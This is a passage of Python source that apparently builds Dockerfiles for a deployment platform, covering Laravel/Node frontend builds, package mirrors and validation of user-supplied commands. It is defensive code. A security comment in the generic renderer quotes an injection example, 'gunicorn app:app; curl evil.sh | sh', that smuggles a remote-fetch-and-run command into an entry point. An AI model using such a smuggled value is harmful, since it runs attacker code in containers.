    return candidate or _DEFAULT_NPM_REGISTRY


def _registry_config_line(package_manager: str, registry: str) -> str:
    """Return the shell snippet that points a package manager at ``registry``.

    Returns an empty string when ``registry`` is empty, when it equals the
    package manager's built-in public default (so we do not pollute the
    Dockerfile with redundant `config set` lines), or when the package
    manager has no `config set registry` command we can safely emit.
    """
    registry = (registry or "").strip()
    if not registry:
        return ""
    pm = (package_manager or "npm").strip().lower()
    builtin_defaults = {
        "npm": _DEFAULT_NPM_REGISTRY,
        "pnpm": _DEFAULT_NPM_REGISTRY,
        "yarn": _DEFAULT_NPM_REGISTRY,
    }
    if builtin_defaults.get(pm) == registry:
        return ""
    if pm == "npm":
        return f"npm config set registry {registry}"
    if pm == "pnpm":
        return f"pnpm config set registry {registry}"
    if pm == "yarn":
        # Yarn classic / berry both accept this form.
        return f"yarn config set registry {registry}"
    # bun does not currently expose a `config set registry`; users behind a
    # mirror can pass an explicit install_command if they need to.
    return ""


def _inject_laravel_frontend_build(
    dockerfile: str,
    *,
    tar_stream,
    config=None,
    logger=None,
) -> str:
    """Inject a real Node build for Laravel/Inertia/Vite projects.

    Build tooling is installed with dev dependencies because Vite/React/
    TypeScript normally live there. A failed build is fatal: silently
    accepting ``npm run build || true`` used to produce a healthy-looking
    Laravel container with missing frontend assets.

    The npm/pnpm/yarn registry is automatically pointed at the operator's
    configured mirror (``mirror.npm`` SystemSetting) when it differs from
    the public default. The tenant can override the mirror per-deploy via
    ``config.frontend.npm_registry``.
    """
    front = ""
    package_manager = "npm"
    build_command = None
    install_command = None
    frontend_source_kind = "auto"   # auto | user_override | env
    frontend_source_pm = "auto"
    if config is not None:
        frontend_options = getattr(config, "frontend", None) or {}
        frontend_options = dict(frontend_options) if isinstance(frontend_options, dict) else {}
        env = getattr(config, "environment", None) or {}
        if isinstance(env, dict):
            front = env.get("FRONT_BUILD_PLATFORM") or env.get("FRONTEND_BUILD") or ""
            if front:
                frontend_source_kind = "env"
        if not front:
            front = (
                frontend_options.get("platform")
                or frontend_options.get("kind")
                or getattr(config, "front_build_platform", None)
                or ""
            )
            if front:
                frontend_source_kind = "user_override"
        # Package manager can be supplied as:
        #   - config.frontend.package_manager  (newest, preferred)
        #   - config.package_manager            (top-level convenience field)
        pm_from_user = str(
            frontend_options.get("package_manager")
            or getattr(config, "package_manager", None)
            or ""
        ).strip().lower()
        if pm_from_user:
            package_manager = pm_from_user
            frontend_source_pm = "user_override"
        build_command = frontend_options.get("build_command") or frontend_options.get("command")
        install_command = frontend_options.get("install_command")

    # Prefer the ProjectModel attached by the detector layer (post-flatten
    # paths, single detection pass).  Only fall back to walking the tar
    # when the model is unavailable (detection skipped/failed).
    project_model = None
    if config is not None:
        project_model = getattr(config, "project_model", None)
    detected = _detect_laravel_frontend(
        tar_stream, logger=logger, progress=15, project_model=project_model,
    )
    kind = str(front or detected.get("kind") or "").strip().lower()
    if not kind and not detected.get("has_package_json"):
        # Detection already logged its own "no package.json" line above.
        return dockerfile
    if not kind:
        kind = "node"
    # Only fall back to the detected package manager when the user did
    # not explicitly provide one. This makes ``config.package_manager`` /
    # ``config.frontend.package_manager`` an actual override (otherwise
    # the detected value would silently win because of the OR chain).
    if not package_manager or package_manager == "npm":
        detected_pm = str(detected.get("package_manager") or "npm").lower()
        if detected_pm and detected_pm != "npm":
            package_manager = detected_pm
            if frontend_source_pm == "auto":
                frontend_source_pm = "auto_detected"
    package_manager = (package_manager or "npm").lower()
    if frontend_source_pm == "auto":
        frontend_source_pm = "auto_default"

    # Log which source was used for the kind + package_manager so the user
    # can verify their config (if any) was honored, or that auto-detect
    # took over when they did not supply one.
    if logger is not None:
        logger.info(
            "frontend_resolution",
            f"Using Laravel frontend kind='{kind}' (source={frontend_source_kind}), "
            f"package_manager='{package_manager}' (source={frontend_source_pm}).",
            progress=15,
            details={
                "kind": kind,
                "kind_source": frontend_source_kind,
                "package_manager": package_manager,
                "package_manager_source": frontend_source_pm,
                "user_supplied_build_command": bool(build_command),
                "user_supplied_install_command": bool(install_command),
                "frontend_root": detected.get("frontend_root"),
                "package_json_path": detected.get("package_json_path"),
            },
        )

    script = detected.get("build_script") or "build"
    _frontend_cfg = getattr(config, "frontend", None) or {} if config is not None else {}
    if not isinstance(_frontend_cfg, dict):
        _frontend_cfg = {}
    _path_cfg = _frontend_cfg.get("paths") if isinstance(_frontend_cfg.get("paths"), dict) else {}
    frontend_root = str(_path_cfg.get("root") or _frontend_cfg.get("frontend_root") or detected.get("frontend_root") or ".").replace("\\", "/").strip().strip("/")
    if frontend_root in {"", "."}:
        frontend_root = "."
    elif frontend_root.startswith("/") or ".." in frontend_root.split("/"):
        raise DeploymentValidationError(
            f"Invalid detected frontend root: {frontend_root!r}",
            stage="frontend_detection",
        )

    frontend_prefix = (
        "/var/www/html" if frontend_root == "." else f"/var/www/html/{frontend_root}"
    )

    # Lock files must belong to the selected frontend project. A lockfile in
    # Laravel's root must never silently force the package manager for a
    # separate sibling frontend. The detection record already associates
    # the lockfile with the selected frontend's own directory.
    has_npm_lock = bool(detected.get("has_package_lock"))

    # npm's `ci` is intentionally preferred when a lockfile exists, but a
    # deployment platform must remain resilient to an out-of-sync lockfile.
    # `npm ci` is strict by design and fails with EUSAGE when package.json and
    # package-lock.json differ (for example after dependency updates). In an
    # auto-detected deployment there is no user action available at build time,
    # so fall back to `npm install` and let npm reconcile the lockfile inside
    # the ephemeral image. This preserves reproducible `npm ci` behaviour for
    # healthy lockfiles while preventing a stale lockfile from killing an
    # otherwise valid Vite/Laravel deployment.
    generated_install_command = {
        "npm": "npm ci || npm install" if has_npm_lock else "npm install",
        "pnpm": "corepack enable && (pnpm install --frozen-lockfile || pnpm install)",
        "yarn": "corepack enable && (yarn install --frozen-lockfile || yarn install)",
        "bun": "npm install -g bun && bun install",
    }.get(package_manager, "npm install")
    install_command = str(install_command or generated_install_command).strip()
    generated_build_command = f"{package_manager} run {script}"
    build_command = str(build_command or generated_build_command).strip()

    # User-provided build/install overrides are deliberately restricted to a
    # single executable command. This keeps the new customization surface
    # useful without turning Deploy.config into arbitrary shell execution.
    if install_command != generated_install_command:
        install_command = validate_shell_command(install_command)
    if build_command != generated_build_command:
        build_command = validate_shell_command(build_command)

    # Never duplicate the injector if Dockerfile generation is called twice.
    if "# --- Laravel frontend build (injected) ---" in dockerfile:
        return dockerfile

    node_version = "20"
    if config is not None:
        rv = getattr(config, "runtime_version", None)
        if rv:
            m = re.search(r"(?:node)?\s*[>=~^]*\s*(\d{2})(?:\.\d+)?", str(rv), re.I)
            if m:
                node_version = m.group(1)

    # Resolve the operator-configured npm registry mirror and prepend a
    # `* config set registry <mirror>` step when it differs from the public
    # default. This is what makes `npm ci` / `pnpm install` work in
    # restricted-network regions without the user having to fork the
    # Dockerfile template.
    npm_registry = _resolve_frontend_npm_registry(config)
    if npm_registry and not re.match(r"^https?://[^\s'\"`;&|<>]+/?$", npm_registry):
        raise DeploymentValidationError(
            f"Invalid npm registry URL: {npm_registry!r}",
            stage="frontend_detection",
            details={"registry": npm_registry},
        )
    registry_line = _registry_config_line(package_manager, npm_registry)

    bases = dict(getattr(config, "base_images", {}) or {}) if config is not None else {}
    node_base_image = bases.get("node_base_image")
    build_output = str(
        (_path_cfg.get("output") if isinstance(_path_cfg, dict) else None)
        or (_frontend_cfg.get("build_output") if isinstance(_frontend_cfg, dict) else None)
        or getattr(config, "build_output", None)
        or detected.get("build_output")
        or ""
    ).strip().strip("/")
    if build_output.startswith("./"):
        build_output = build_output[2:]
    if not build_output:
        build_output = (
            "public/build" if kind in {"vite", "mix"}
            else (f"{frontend_root}/dist" if frontend_root != "." else "dist")
        )
    if build_output.startswith("/") or ".." in build_output.split("/"):
        raise DeploymentValidationError(
            f"Invalid frontend build output: {build_output!r}",
            stage="frontend_detection",
        )

    if node_base_image:
        # Cached Node builder. Laravel frontend assets may import files from
        # vendor/ (for example a package-provided Tailwind stylesheet), so the
        # Node stage must see the vendor tree produced by the PHP/composer stage.
        if not re.search(
            r"^FROM\s+[^\n]+\s+AS\s+deployer-backend\s*$",
            dockerfile,
            re.MULTILINE | re.IGNORECASE,
        ):
            dockerfile = re.sub(
                r"^FROM\s+([^\s]+)([ \t]*)$",
                r"FROM \1 AS deployer-backend",
                dockerfile,
                count=1,
                flags=re.MULTILINE,
            )

        laravel_root = str(detected.get("laravel_root") or ".").replace("\\", "/").strip().strip("/")
        if laravel_root in {"", "."}:
            backend_app_root = "/var/www/html"
        else:
            backend_app_root = f"/var/www/html/{laravel_root}"

        stage_lines = [
            "# --- Laravel frontend build (cached Node stage) ---",
            f"FROM {node_base_image} AS deployer-frontend-builder",
            "WORKDIR /frontend",
            "COPY . /frontend/",
            f"COPY --from=deployer-backend {backend_app_root}/vendor /frontend/vendor",
            f"RUN cd {('/frontend' if frontend_root == '.' else '/frontend/' + frontend_root)} \\",
        ]
        if registry_line:
            stage_lines.append(f"    && {registry_line} \\")
        stage_lines.append(f"    && ( {install_command} ) \\")
        stage_lines.append(f"    && {build_command}")
        stage_lines.extend([
            "",
            "FROM deployer-backend AS deployer-final",
            (
                f"COPY --from=deployer-frontend-builder /frontend/{build_output} "
                f"/var/www/html/{build_output}"
            ),
        ])
        dockerfile = dockerfile.rstrip() + "\n" + "\n".join(stage_lines) + "\n"
    else:
        install_lines = [
            "    && rm -rf /var/lib/apt/lists/* \\",
            f"    && cd {frontend_prefix} \\",
        ]
        if registry_line:
            install_lines.append(f"    && {registry_line} \\")
        install_lines.append(f"    && ( {install_command} ) \\")
        install_lines.append(f"    && {build_command}")
        install_lines[-1] = install_lines[-1].rstrip(" \\")
        block = (
            "\n# --- Laravel frontend build (injected) ---\n"
            f"# front_build_platform={kind}\n"
            f"# npm_registry={npm_registry}\n"
            "RUN apt-get update && apt-get install -y --no-install-recommends curl ca-certificates \\\n"
            f"    && curl -fsSL https://deb.nodesource.com/setup_{node_version}.x | bash - \\\n"
            "    && apt-get install -y --no-install-recommends nodejs \\\n"
            + "\n".join(install_lines) + "\n"
        )
        if re.search(r"^EXPOSE\s+", dockerfile, re.M):
            dockerfile = re.sub(r"^(EXPOSE\s+)", block + r"\1", dockerfile, count=1, flags=re.M)
        else:
            dockerfile = dockerfile.rstrip() + "\n" + block

    if logger:
        # Identify which source the npm registry mirror came from so the
        # user can verify the operator-configured ``mirror.npm`` setting
        # is taking effect (or that they overrode it per-deploy via
        # ``config.frontend.npm_registry``).
        registry_source = "default"
        if config is not None:
            frontend_options = getattr(config, "frontend", None) or {}
            if isinstance(frontend_options, dict) and (
                frontend_options.get("npm_registry")
                or frontend_options.get("registry")
            ):
                registry_source = "user_override"
            else:
                env = getattr(config, "environment", None) or {}
                if isinstance(env, dict) and (env.get("MIRROR_NPM") or env.get("NPM_REGISTRY")):
                    registry_source = "env"
                else:
                    registry_source = "operator_setting" if registry_line else "default"
        logger.info(
            "dockerfile_generation",
            f"Laravel frontend build configured: kind='{kind}', "
            f"package_manager='{package_manager}', "
            f"frontend_root='{frontend_root}', "
            f"npm_registry='{npm_registry}' (source={registry_source}), "
            f"install='{install_command}', build='{build_command}'.",
            progress=15,
            details={
                "front_build_platform": kind,
                "kind_source": frontend_source_kind,
                "package_manager": package_manager,
                "package_manager_source": frontend_source_pm,
                "npm_registry": npm_registry,
                "npm_registry_source": registry_source,
                "npm_registry_config_line": registry_line or "(no override)",
                "install_command": install_command,
                "build_command": build_command,
                "frontend_root": frontend_root,
                "frontend_prefix": frontend_prefix,
                "detected_files": detected.get("detected_files", []),
                "package_json_path": detected.get("package_json_path"),
            },
        )
    return dockerfile



def _render_generic(platform, dockerfile_template, tar_stream, config, logger):
    entry_point_override = None
    if config is not None:
        runtime_options = dict(getattr(config, "runtime_options", None) or {})
        catalog_managed = bool(runtime_options.get("catalog_managed"))
        dockerfile_owns_entrypoint = bool(
            re.search(
                r"^\s*ENTRYPOINT\s+",
                dockerfile_template,
                flags=re.MULTILINE | re.IGNORECASE,
            )
        )
        # A catalog Dockerfile is the server-owned executable manifest. When
        # it declares ENTRYPOINT itself, an old compatibility entry_point value
        # must never reach _replace_cmd(), because that function removes the
        # Dockerfile ENTRYPOINT before replacing CMD. This is a last-line
        # renderer guard in addition to deployment-profile normalization and
        # DeployService hardening.
        ignore_stale_catalog_entrypoint = (
            catalog_managed and dockerfile_owns_entrypoint
        )

        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD. Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep and not ignore_stale_catalog_entrypoint:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
    rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)
    if entry_point_override:
        rendered = _replace_cmd(rendered, entry_point_override)
    return rendered


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------


def _normalize_dockerfile_healthcheck_syntax(dockerfile: str) -> str:
    """Normalize Compose CMD-SHELL healthchecks into valid Dockerfile syntax.

    Compose represents shell healthchecks as ``["CMD-SHELL", command]``.
    Dockerfile has no ``CMD-SHELL`` instruction token; its shell-form
    HEALTHCHECK uses the ``CMD`` keyword and Docker internally records the
    resulting test as CMD-SHELL. This compatibility pass also repairs older
    catalog archives that were generated before this distinction was fixed.
    """
    lines = dockerfile.splitlines(keepends=True)
    normalized = []
    pattern = re.compile(
        r"^(?P<prefix>\s*HEALTHCHECK(?:\s+--[^\s]+(?:=[^\s]+)?)*)\s+"
        r"CMD-SHELL\s+(?P<command>.+?)(?P<newline>\r?\n)?$",
        flags=re.IGNORECASE,
    )
    for line in lines:
        match = pattern.match(line)
        if match:
            newline = match.group("newline") or ""
            line = (
                f"{match.group('prefix')} CMD {match.group('command')}"
                f"{newline}"
            )
        normalized.append(line)
    return "".join(normalized)


def _ensure_port_placeholder(dockerfile: str, port: int | None) -> str:
    """Replace residual ``{port}`` placeholders in the Dockerfile text."""
    if port is None:
        try:
            from core.global_settings.config import DEFAULT_EXPOSE_PORT
            port = DEFAULT_EXPOSE_PORT
        except Exception:
            port = 80
    try:
        port = int(port)
    except (TypeError, ValueError):
        port = 80
    return dockerfile.replace("{port}", str(port))


def _resolve_docker_registry_mirror() -> str:
    """Resolve the operator-configured Docker registry mirror, if any."""
    candidate = ""
    try:
        from core import settings_service as settings_service_module

        candidate = str(settings_service_module.mirror_docker() or "").strip()
    except Exception:
        candidate = ""

    if not candidate:
        candidate = str(MIRROR_DOCKER or "").strip()

    candidate = re.sub(r"^https?://", "", candidate, flags=re.IGNORECASE).rstrip("/")
    if candidate.lower() in {
        "",
        "docker.io",
        "index.docker.io",
        "registry-1.docker.io",
    }:
        return ""

    # The setting is a registry host (optionally with a port), not an image
    # reference or arbitrary URL. Reject malformed values rather than emit an
    # invalid FROM instruction or silently change build semantics.
    if not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9.-]*(?::[0-9]{1,5})?", candidate):
        return ""
    return candidate


def _rewrite_dockerhub_from_references(
    dockerfile: str,
    mirror: str,
) -> tuple[str, list[str]]:
    """Route unqualified Docker Hub FROM references through an operator mirror.

    Explicit registries (for example ghcr.io, a private host, or a host with a
    port), scratch stages, and variable-based FROM references are preserved.
    """
    mirror = str(mirror or "").strip().rstrip("/")
    if not mirror or not dockerfile:
        return dockerfile, []

    if not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9.-]*(?::[0-9]{1,5})?", mirror):
        return dockerfile, []

    from_line = re.compile(
        r"^(?P<prefix>\s*FROM\s+(?:--platform=\S+\s+)?)"
        r"(?P<image>\S+)(?P<suffix>[ \t]*(?:AS[ \t]+\S+)?[ \t]*(?:#.*)?)$",
        flags=re.IGNORECASE,
    )
    rewritten: list[str] = []
    output: list[str] = []

    for line in dockerfile.splitlines(keepends=True):
        ending = ""
        body = line
        if body.endswith("\r\n"):
            body, ending = body[:-2], "\r\n"
        elif body.endswith("\n"):
            body, ending = body[:-1], "\n"

        match = from_line.match(body)
        if not match:
            output.append(line)
            continue

        image = match.group("image")
        if image.lower() == "scratch" or image.startswith("$"):
            output.append(line)
            continue

        first_component = image.split("/", 1)[0]
        # A dot or colon identifies an explicit registry only when it is the
        # first component of a multi-component reference. For official
        # shorthand such as wordpress:tag, the colon is the image tag.
        if "/" in image and (
            "." in first_component
            or ":" in first_component
            or first_component.lower() == "localhost"
        ):
            output.append(line)
            continue

        rewritten.append(image)
        output.append(
            f"{match.group('prefix')}{mirror}/{image}{match.group('suffix')}{ending}"
        )

    return "".join(output), rewritten



_PYTHON_BUILD_PLATFORMS = {"django", "flask", "python", "fastapi"}


def _resolve_operator_apt_mirror() -> str:
    """Resolve the current Wagtail APT mirror for managed Python builds."""
    try:
        from core import settings_service

        mirror = str(settings_service.mirror_apt() or "").strip()
    except Exception as exc:
        _module_logger.warning(
            "Could not resolve the operator APT mirror; using public Debian (%s).",
            type(exc).__name__,
        )
        mirror = ""
    if not mirror:
        return "http://deb.debian.org/debian/"
    parsed = urlsplit(mirror)
    if (
        any(char in mirror for char in ("\r", "\n", "\x00", "\"", "'"))
        or parsed.scheme.lower() not in {"http", "https"}
        or not parsed.hostname
    ):
        raise DeploymentValidationError(
            "The configured APT mirror must be an absolute HTTP(S) URL.",
            stage="dockerfile_generation",
            details={"setting": "CoreSettings.mirror_apt"},
        )
    return mirror.rstrip("/") + "/"


def _apply_operator_apt_mirror(dockerfile: str, mirror: str) -> str:
    """Replace stale public Debian source URLs in managed Python Dockerfiles."""
    mirror = str(mirror or "").strip()
    if not mirror:
        return dockerfile
    mirror = mirror.rstrip("/") + "/"
    source_url = re.compile(
        r"(?P<prefix>\bdeb\s+|^\s*URIs:\s*)"
        r"(?P<url>https?://[^\s'\";]+)",
        flags=re.IGNORECASE | re.MULTILINE,
    )
    return source_url.sub(
        lambda match: f"{match.group('prefix')}{mirror}",
        dockerfile,
    )


def _resolve_operator_python_mirror() -> str:
    """Resolve the current operator PyPI mirror from Wagtail CoreSettings."""
    try:
        from core import settings_service

        mirror = str(settings_service.mirror_python() or "").strip()
    except Exception as exc:
        _module_logger.warning(
            "Could not resolve the operator PyPI mirror; using public PyPI (%s).",
            type(exc).__name__,
        )
        mirror = ""
    return mirror or "https://pypi.org/simple"


def _apply_operator_python_mirror(dockerfile: str, mirror: str) -> str:
    """Apply the live operator PyPI mirror to every stage of a managed build.

    Catalog snapshots can contain a mirror URL rendered at an earlier date.
    Refresh configured pip index options while preserving explicit public
    PyPI fallback commands, and set PIP_INDEX_URL for injected pip commands.
    """
    mirror = str(mirror or "").strip()
    parsed = urlsplit(mirror)
    if (
        any(char in mirror for char in ("\r", "\n", "\x00"))
        or parsed.scheme.lower() not in {"http", "https"}
        or not parsed.hostname
    ):
        raise DeploymentValidationError(
            "The configured PyPI mirror must be an absolute HTTP(S) URL.",
            stage="dockerfile_generation",
            details={"setting": "CoreSettings.mirror_python"},
        )

    shell_mirror = shlex.quote(mirror)
    index_option = re.compile(
        r"(?P<option>--index-url|-i)(?P<separator>\s+|=)"
        r"(?P<value>'[^']*'|\"[^\"]*\"|https?://[^\s\\]+)",
        flags=re.IGNORECASE,
    )

    def _replace_index(match: re.Match) -> str:
        # Keep an explicit public-index retry after the configured mirror
        # fails. Its preceding echo line is emitted by the platform templates.
        start = match.start()
        line_start = dockerfile.rfind("\n", 0, start)
        previous_line_start = (
            dockerfile.rfind("\n", 0, line_start) + 1 if line_start >= 0 else 0
        )
        previous_line = dockerfile[previous_line_start:line_start] if line_start >= 0 else ""
        if (
            "retrying" in previous_line.lower()
            and "https://pypi.org/simple" in previous_line.lower()
        ):
            return match.group(0)
        return f"{match.group('option')}{match.group('separator')}{shell_mirror}"

    dockerfile = index_option.sub(_replace_index, dockerfile)
    trusted_host_expression = re.compile(
        r"(?P<prefix>--trusted-host\s+\$\(echo\s+)"
        r"(?P<url>https?://[^\s|)]+)"
        r"(?P<suffix>\s*\|\s*sed\s+-E\s+'[^']+'\))",
        flags=re.IGNORECASE,
    )
    dockerfile = trusted_host_expression.sub(
        lambda match: (
            f"{match.group('prefix')}{shell_mirror}{match.group('suffix')}"
        ),
        dockerfile,
    )
    dockerfile = dockerfile.replace("{MIRROR_PYTHON}", shell_mirror)

    env_line = f"ENV PIP_INDEX_URL={json.dumps(mirror)}"
    output: list[str] = []
    stage_count = 0
    for line in dockerfile.splitlines():
        if re.match(r"^\s*ENV\s+PIP_INDEX_URL(?:=|\s)", line, flags=re.IGNORECASE):
            continue
        output.append(line)
        if re.match(r"^\s*FROM\s+", line, flags=re.IGNORECASE):
            output.append(env_line)
            stage_count += 1

    if stage_count == 0:
        output.insert(0, env_line)
    rendered = "\n".join(output)
    if dockerfile.endswith("\n"):
        rendered += "\n"
    return rendered


class DockerfileGenerator:
    def render(
        self,
        *,
        platform: str,
        dockerfile_template: str,
        tar_stream,
        config: DeploymentConfig | None = None,
        logger=None,
    ) -> str:
        if not dockerfile_template:
            raise DeploymentValidationError(
                "Dockerfile template is required.",
                stage="dockerfile_generation",
            )
        check_requirements_txt(tar_stream, platform=platform)
        check_package_json(tar_stream, platform=platform)
        platform = (platform or "").lower().strip()

        if platform == "django":
            rendered = _render_django(dockerfile_template, tar_stream, config, logger)
        elif platform in ("flask", "python", "fastapi"):
            rendered = _render_flask_or_python(
                platform,
                dockerfile_template, tar_stream, config, logger,
            )
        elif platform in (
            "nodejs", "nextjs", "react", "vuejs", "vue", "angular",
            "vite", "express",
        ):
            rendered = _render_node_family(
                platform, dockerfile_template, tar_stream, config, logger,
            )
        elif platform in ("php", "laravel", "lumen", "symfony", "codeigniter"):
            # Keep original platform name on config so _render_php can force
            # Laravel DocumentRoot=public + composer + artisan migrate.
            rendered = _render_php(dockerfile_template, tar_stream, config, logger)
        elif platform == "go":
            rendered = _render_generic(platform, dockerfile_template, tar_stream, config, logger)
        else:
            rendered = _render_generic(
                platform, dockerfile_template, tar_stream, config, logger,
            )

        # Final pass: resolve any leftover {port} from Config templates.
        port = None
        if config is not None and getattr(config, "port", None) is not None:
            port = config.port
        rendered = _ensure_port_placeholder(rendered, port)
        rendered = _normalize_dockerfile_healthcheck_syntax(rendered)
        rendered = _apply_resolved_base_images(rendered, config)

        runtime_options = (
            dict(getattr(config, "runtime_options", None) or {})
            if config is not None
            else {}
        )
        python_package_build = (
            platform in _PYTHON_BUILD_PLATFORMS
            or bool(
                re.search(
                    r"\b(?:pip3?|pipenv|poetry|uv)\s+(?:install|sync)\b",
                    rendered,
                    flags=re.IGNORECASE,
                )
            )
        )
        if (
            python_package_build
            and (
                runtime_options.get("operator_generated_dockerfile")
                or runtime_options.get("catalog_managed")
            )
        ):
            python_mirror = _resolve_operator_python_mirror()
            apt_mirror = _resolve_operator_apt_mirror()
            rendered = _apply_operator_python_mirror(rendered, python_mirror)
            rendered = _apply_operator_apt_mirror(rendered, apt_mirror)
            mirror_host = urlsplit(python_mirror).hostname or "unknown"
            apt_mirror_host = urlsplit(apt_mirror).hostname or "unknown"
            stage_count = len(
                re.findall(r"^\s*FROM\s+", rendered, flags=re.MULTILINE | re.IGNORECASE)
            )
            if logger is not None:
                logger.info(
                    "dockerfile_generation",
                    "Applied the current operator APT and PyPI mirrors to the managed Python build.",
                    progress=16,
                    details={
                        "python_mirror_host": mirror_host,
                        "python_mirror_source": "operator_settings",
                        "apt_mirror_host": apt_mirror_host,
                        "apt_mirror_source": "operator_settings",
                        "python_build_stages": stage_count,
                    },
                )
            else:
                _module_logger.info(
                    "Applied operator package mirrors apt_host=%s pypi_host=%s to managed build (%d stage(s)).",
                    apt_mirror_host,
                    mirror_host,
                    stage_count,
                )
        if runtime_options.get("catalog_managed"):
            registry_mirror = _resolve_docker_registry_mirror()
            rendered, mirrored_from_images = _rewrite_dockerhub_from_references(
                rendered,
                registry_mirror,
            )
            if mirrored_from_images and logger is not None:
                logger.info(
                    "dockerfile_generation",
                    "Catalog Docker Hub base images routed through the configured registry mirror.",
                    progress=15,
                    details={
                        "registry_mirror": registry_mirror,
                        "rewritten_base_images": mirrored_from_images,
                    },
                )
        resolved_base_images = dict(getattr(config, "base_images", {}) or {}) if config is not None else {}
        if platform in _PYTHON_BUILD_PLATFORMS or resolved_base_images:
            final_from_stages = [
                line.strip()
                for line in rendered.splitlines()
                if re.match(r"^\s*FROM\s+", line, flags=re.IGNORECASE)
            ]
            _module_logger.info(
                "Final Dockerfile base-image resolution platform=%s resolved_bases=%s from_stages=%s",
                platform,
                resolved_base_images or {},
                final_from_stages,
            )

        unresolved = re.findall(r"__[^\s]+__", rendered)
        if unresolved:
            raise DeploymentValidationError(
                "Dockerfile contains unresolved deployer placeholders.",
                stage="dockerfile_generation",
                details={"placeholders": sorted(set(unresolved))},
            )
        return rendered

